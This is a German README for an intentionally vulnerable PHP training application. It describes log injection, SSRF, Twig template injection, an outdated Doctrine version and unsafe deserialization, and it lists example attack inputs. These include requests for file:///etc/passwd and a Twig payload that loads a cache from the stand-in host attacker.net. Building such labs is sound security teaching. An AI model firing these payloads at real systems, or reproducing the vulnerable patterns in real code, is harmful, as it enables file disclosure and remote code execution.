# Vulnerable PHP Application

Diese PHP-Anwendung enthält **absichtlich Schwachstellen** für Sicherheitstests und Bildungszwecke.

## ⚠️ WARNUNG

**Diese Anwendung ist NICHT für den Produktionseinsatz gedacht!** Sie enthält bekannte Sicherheitsschwachstellen.

## Installation

```bash
composer install
```

## Enthaltene Schwachstellen

### 1. Monolog 1.7.0 - Log Injection
- **Paket**: `monolog/monolog` Version 1.7.0
- **Schwachstelle**: Log Injection durch ungefilterte Benutzereingaben
- **Verwendung**: In `index.php` wird Benutzereingabe direkt geloggt
- **Ausnutzung**: Spezielle Zeichen können Log-Dateien manipulieren

### 2. Guzzle 6.0.0 - SSRF (Server-Side Request Forgery)
- **Paket**: `guzzlehttp/guzzle` Version 6.0.0
- **Schwachstelle**: Fehlende URL-Validierung ermöglicht SSRF-Angriffe
- **Verwendung**: HTTP-Requests werden ohne Validierung ausgeführt
- **Ausnutzung**: Zugriff auf interne Netzwerkressourcen möglich

### 3. Twig 1.18.0 - Template Injection
- **Paket**: `twig/twig` Version 1.18.0
- **Schwachstelle**: Template Injection durch deaktiviertes Auto-Escape
- **Verwendung**: Benutzereingaben werden direkt in Templates verwendet
- **Ausnutzung**: Code-Injection über Template-Syntax möglich

### 4. Doctrine ORM 2.3.0 - Alte Version
- **Paket**: `doctrine/orm` Version 2.3.0
- **Schwachstelle**: Alte Version mit bekannten Sicherheitslücken
- **Hinweis**: Wird in diesem Beispiel nicht aktiv verwendet, aber installiert

### 5. Unsichere Deserialisierung
- **Schwachstelle**: Direkte Deserialisierung von Benutzereingaben
- **Verwendung**: POST-Daten werden ohne Validierung deserialisiert
- **Ausnutzung**: PHP Object Injection möglich

## Verwendung

1. Starten Sie einen lokalen PHP-Server:
```bash
php -S localhost:8000
```

2. Öffnen Sie `http://localhost:8000` im Browser

3. Testen Sie die verschiedenen Schwachstellen über das Web-Interface

## Beispiel-Angriffe

### Log Injection
```
?message=%0A[ERROR] Admin Login Failed
```

### SSRF
```
?url=http://localhost:8080/admin
?url=file:///etc/passwd
```

### Template Injection
```
?template=../../etc/passwd
?name={{7*7}}
?message={{_self.env.setCache("ftp://attacker.net:2121")}}{{_self.env.getCache("http://attacker.net:8080/")}}
```

## Sicherheitstests

Diese App kann mit folgenden Tools getestet werden:
- OWASP ZAP
- Burp Suite
- SonarQube
- Snyk
- Composer Security Checker

## Lizenz

Nur für Bildungs- und Testzwecke.

